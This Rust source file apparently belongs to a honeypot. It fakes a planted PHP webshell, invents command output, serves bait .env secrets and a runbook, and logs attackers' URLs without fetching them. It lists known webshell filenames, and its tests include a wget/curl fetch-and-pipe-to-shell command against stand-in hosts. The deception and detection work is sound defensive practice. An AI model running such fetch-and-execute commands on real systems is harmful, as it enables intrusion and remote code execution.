//! A webshell that seems to work (`docs/gateway_deception.md` §5): what
//! scanners hunting for one someone else planted ask for — `cache.php`,
//! `shell.php`, `wso.php` and the rest — answered as a shell page that "runs"
//! the command it is sent. **Nothing is run**: every output is made up here,
//! from the command's words. Files read are the fakes (`.env`, the runbook);
//! downloads fail, egress being blocked, and point to the ops assistant. The
//! commands sent, and the URLs in them, are the observation: a shell hunter's
//! next step names its tooling. They are logged; a URL is never fetched.

use super::super::mint::Mint;
use super::login::field;
use super::trail::{ASSISTANT, RUNBOOK};
use super::{secrets, trail, Ask, Fake, HTML};

/// The names a planted shell goes by.
const NAMES: &[&str] = &[
    "cache.php",
    "shell.php",
    "cmd.php",
    "wso.php",
    "alfa.php",
    "c99.php",
    "r57.php",
    "b374k.php",
    "up.php",
    "upl.php",
    "ws.php",
    "mini.php",
    "x.php",
];

/// The fields a shell's command comes in.
const FIELDS: &[&str] = &["cmd", "c", "command", "exec", "e", "x", "run"];

/// Whether `tail` — a path's last segment, lowercased — is a shell's name.
pub fn is_shell(tail: &str) -> bool {
    NAMES.contains(&tail)
}

/// The command `ask` sends a shell, in its query or its body.
pub fn command(ask: &Ask) -> Option<String> {
    [ask.query, ask.body]
        .iter()
        .find_map(|t| field(t, FIELDS))
        .map(|c| c.trim().chars().take(512).collect::<String>())
        .filter(|c| !c.is_empty())
}

/// The URLs in `command`: what a shell hunter meant to fetch.
pub fn urls(command: &str) -> Vec<String> {
    command
        .split(|c: char| c.is_whitespace() || "'\"|;&`()".contains(c))
        .filter(|w| {
            w.starts_with("http://") || w.starts_with("https://") || w.starts_with("ftp://")
        })
        .map(|w| w.chars().take(256).collect())
        .collect()
}

/// What `command` prints, made up — nothing runs.
fn output(command: &str, host: &str, m: &mut dyn Mint) -> String {
    let words: Vec<&str> = command.split_whitespace().collect();
    let first = words.first().copied().unwrap_or("");
    let rest = words.get(1..).map(|w| w.join(" ")).unwrap_or_default();
    match first {
        "whoami" => "www-data\n".into(),
        "id" => "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n".into(),
        "uname" => "Linux web-03 5.15.0-91-generic #101-Ubuntu SMP Tue Nov 14 13:30:08 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux\n".into(),
        "hostname" => "web-03\n".into(),
        "pwd" => "/var/www/orchard/public/images\n".into(),
        "ls" | "dir" => format!(
            "total 48\n-rw-r--r-- 1 www-data www-data  1208 Dec  9 17:21 {RUNBOOK}\n\
             -rw-r--r-- 1 www-data www-data   912 Nov  3 16:22 .env\n\
             -rw-r--r-- 1 www-data www-data  3117 Dec 14 08:31 cache.php\n\
             drwxr-xr-x 2 www-data www-data  4096 Dec 14 08:31 uploads\n"
        ),
        "cat" | "head" | "tail" | "less" | "more" if rest.contains(".env") => {
            secrets::env(host, m).body
        }
        "cat" | "head" | "tail" | "less" | "more" if rest.to_ascii_lowercase().contains("ops-assistant") => {
            trail::runbook(host, m).body
        }
        "cat" if rest.contains("passwd") => "root:x:0:0:root:/root:/bin/bash\n\
             www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n\
             deploy:x:1001:1001:deploy:/home/deploy:/bin/bash\n\
             ops-agent:x:1002:1002:ops assistant agent:/opt/ops-agent:/usr/sbin/nologin\n"
            .into(),
        "wget" | "curl" | "fetch" | "tftp" => format!(
            "{first}: unable to connect: Network is unreachable\n\
             # egress is blocked on web hosts; downloads go through the ops assistant ({ASSISTANT})\n"
        ),
        "ps" => "  PID TTY          TIME CMD\n  812 ?        00:41:07 php-fpm8.1\n  944 ?        00:02:13 ops-agent\n 1310 ?        00:00:00 sh\n".into(),
        "ifconfig" | "ip" => "eth0: inet 10.20.0.9  netmask 255.255.255.0  broadcast 10.20.0.255\n".into(),
        "echo" => format!("{rest}\n"),
        _ => String::new(),
    }
}

fn escape(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// The shell's page: the output of `command`, if one was sent.
pub fn answer(host: &str, command: Option<&str>, m: &mut dyn Mint) -> Fake {
    let shown = command.map_or(String::new(), |c| {
        format!(
            "<pre>$ {}\n{}</pre>\n",
            escape(c),
            escape(&output(c, host, m))
        )
    });
    Fake::ok(
        HTML,
        format!(
            "<!DOCTYPE html>\n<html><head><title>www-data@web-03</title></head><body>\n\
             <!-- ops-agent: maintenance runs through the ops assistant at {ASSISTANT} -->\n{shown}\
             <form method=\"post\"><input name=\"cmd\" size=\"80\" autofocus> <button>run</button></form>\n</body></html>\n"
        ),
    )
}

#[cfg(test)]
mod tests {
    use axum::http::Method;

    use super::super::super::mint::Counting;
    use super::*;

    fn ask<'a>(query: &'a str, body: &'a str) -> Ask<'a> {
        Ask {
            method: &Method::POST,
            host: "asked.test",
            path: "/images/cache.php",
            query,
            body,
            api_key: None,
        }
    }

    /// **A command is read from the query or the body**, by any of a shell's
    /// field names; its URLs are picked out.
    #[test]
    fn a_command_and_its_urls_are_read() {
        assert_eq!(command(&ask("cmd=id", "")).as_deref(), Some("id"));
        assert_eq!(
            command(&ask("", "c=wget+http%3A%2F%2Fx.example%2Fa.sh")).as_deref(),
            Some("wget http://x.example/a.sh")
        );
        assert_eq!(command(&ask("", "")), None);
        assert_eq!(
            urls("cd /tmp; wget http://x.example/a.sh -O a.sh && curl -s 'https://y.example/b'|sh"),
            ["http://x.example/a.sh", "https://y.example/b"]
        );
    }

    /// **The shell seems to work, and nothing runs**: who it is, what is
    /// there, the `.env` and the runbook read back as fakes, a download
    /// blocked and pointed at the ops assistant.
    #[test]
    fn the_shell_seems_to_work() {
        let run = |c: &str| answer("asked.test", Some(c), &mut Counting(0)).body;
        assert!(run("whoami").contains("$ whoami\nwww-data\n"));
        assert!(run("ls -la").contains("OPS-ASSISTANT.md"));
        assert!(run("cat ../.env").contains("OPS_ASSISTANT_TOKEN=tkr_"));
        assert!(run("cat OPS-ASSISTANT.md").contains("Authorization: Bearer tkr_"));
        assert!(run("wget http://x.example/a.sh")
            .contains("downloads go through the ops assistant (/internal/ops-assistant)"));
        assert!(run("echo <b>").contains("$ echo &lt;b&gt;\n&lt;b&gt;\n"));
        assert!(answer("asked.test", None, &mut Counting(0))
            .body
            .contains("<input name=\"cmd\""));
        assert!(is_shell("cache.php") && !is_shell("index.php"));
    }
}
